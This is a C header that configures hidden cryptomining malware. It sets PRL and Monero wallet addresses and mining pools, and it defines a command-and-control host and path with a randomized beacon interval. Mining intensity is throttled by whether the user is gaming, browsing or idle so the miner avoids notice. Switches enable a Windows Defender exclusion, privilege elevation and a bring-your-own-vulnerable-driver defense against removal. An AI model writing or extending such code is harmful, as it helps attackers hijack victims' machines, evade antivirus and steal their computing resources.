#pragma once
#define WALLET_PRL   L"prl1p7pmp52dk5rle9qahp7s3ttwml3adj254ukm9ynnhfw68lne5ztpsmc4pls"
#define WALLET_XMR   L"43ikuAwXqhXU79XktMAr5oASKQ7x655FGgvVHYpFp9uuftNytsDcBAjNMnNxARB94vhQRhbqocRumJN1rmXgQs2g5CMsmBG"
#define WORKER_TAG   L"c1"
#define CFG_HOST     L"your-project.pages.dev"
#define CFG_PATH     L"/cfg.txt"
#define C2_PATH      L"/cmd"
#define C2_MIN_S     480
#define C2_MAX_S     720
#define C2_TIMEOUT_S 12

#define POOL_GPU1    L"stratum+tcp://global.pearlfortune.org:8888"
#define POOL_GPU2    L"stratum+tcp://prl.2miners.com:1818"
#define POOL_CPU1    L"stratum+ssl://pool.hashvault.pro:443"
#define POOL_CPU2    L"stratum+ssl://xmr-eu1.nanopool.org:14433"

#define PCT_DEFAULT  35
#define PCT_BROWSE   50
#define PCT_GAME     20
#define PCT_IDLE     100
#define CPU_ACTIVE   50
#define CPU_IDLE     80
#define BATT_FLOOR   25
#define INTENSITY_MAX 31

#define DEBOUNCE_MS  45000
#define COOLDOWN_MS  180000
#define IDLE_FULL_S  600

#define HAVE_DRIVER        0
#define ADD_DEFENDER_EXCL  1
#define USE_ELEVATION      1
#define MIN_BUILD          19041

#define HAVE_BYOVD         1
#define BYOVD_PROTECT      1

static inline int PctToIntensity(int pct) {
    int v = (pct * INTENSITY_MAX + 50) / 100;
    return v < 1 ? 1 : (v > INTENSITY_MAX ? INTENSITY_MAX : v);
}